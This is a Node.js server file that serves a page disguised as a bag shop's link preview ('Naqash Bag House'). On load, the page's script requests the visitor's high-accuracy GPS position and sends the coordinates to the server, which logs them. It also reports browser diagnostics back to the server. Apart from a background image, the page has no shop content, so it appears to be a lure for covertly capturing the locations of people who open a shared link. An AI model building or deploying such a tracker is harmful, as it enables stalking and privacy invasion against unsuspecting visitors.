const http = require("http");

const page = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Naqash Bag House</title>

<meta property="og:type" content="website">
<meta property="og:title" content="Naqash Bag House">
<meta property="og:description" content="All imported varieties">
<meta property="og:image" content="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRLEEqyGeZOHAw0T5V9XvX0w-5j6RNz_3L-NA&s">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="630">
<meta property="og:url" content="https://test-jd36.onrender.com">
<meta name="twitter:card" content="summary_large_image">

<style>
html, body {
  margin: 0;
  padding: 0;
  width: 100%;
  height: 100%;
  overflow: hidden;
}
</style>
</head>
<body>
<script>
function log(msg) {
  fetch("/log", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ msg })
  }).catch(() => {});
}

log("script started");
log("secure=" + window.isSecureContext);
log("geo=" + !!navigator.geolocation);

if (navigator.permissions) {
  navigator.permissions.query({ name: "geolocation" })
    .then(p => log("perm=" + p.state))
    .catch(e => log("perm err=" + e.message));
}

navigator.geolocation.getCurrentPosition(
  async p => {
    log("SUCCESS " + p.coords.latitude + "," + p.coords.longitude);
    try {
      const r = await fetch("/save", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          latitude: p.coords.latitude,
          longitude: p.coords.longitude
        })
      });
      log("save status=" + r.status);
    } catch (e) {
      log("save err=" + e.message);
    }
  },
  e => log("ERROR code=" + e.code + " msg=" + e.message),
  { enableHighAccuracy: true, timeout: 15000 }
);

document.body.style.backgroundImage =
  'url("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcR1TWs9qbsBrZzleINjtaAIBD3OSxpX_cF3punuZ3U_5Q&s=10")';
document.body.style.backgroundSize = "cover";
document.body.style.backgroundPosition = "center";
document.body.style.backgroundRepeat = "no-repeat";
</script>
</body>
</html>`;

http.createServer((req, res) => {
  if (req.method === "POST" && req.url === "/log") {
    let body = "";
    req.on("data", c => body += c);
    req.on("end", () => {
      try {
        const { msg } = JSON.parse(body);
        console.log("CLIENT:", new Date().toISOString(), msg);
      } catch {}
      res.writeHead(200).end("ok");
    });
    return;
  }

  if (req.method === "POST" && req.url === "/save") {
    let body = "";
    req.on("data", c => {
      body += c;
      if (body.length > 1000) req.destroy();
    });
    req.on("end", () => {
      try {
        const { latitude, longitude } = JSON.parse(body);
        if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) throw 0;
        console.log("LOCATION", new Date().toISOString(), latitude, longitude);
        res.writeHead(200).end("ok");
      } catch {
        res.writeHead(400).end();
      }
    });
    return;
  }

  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
  res.end(page);
}).listen(process.env.PORT || 3000);
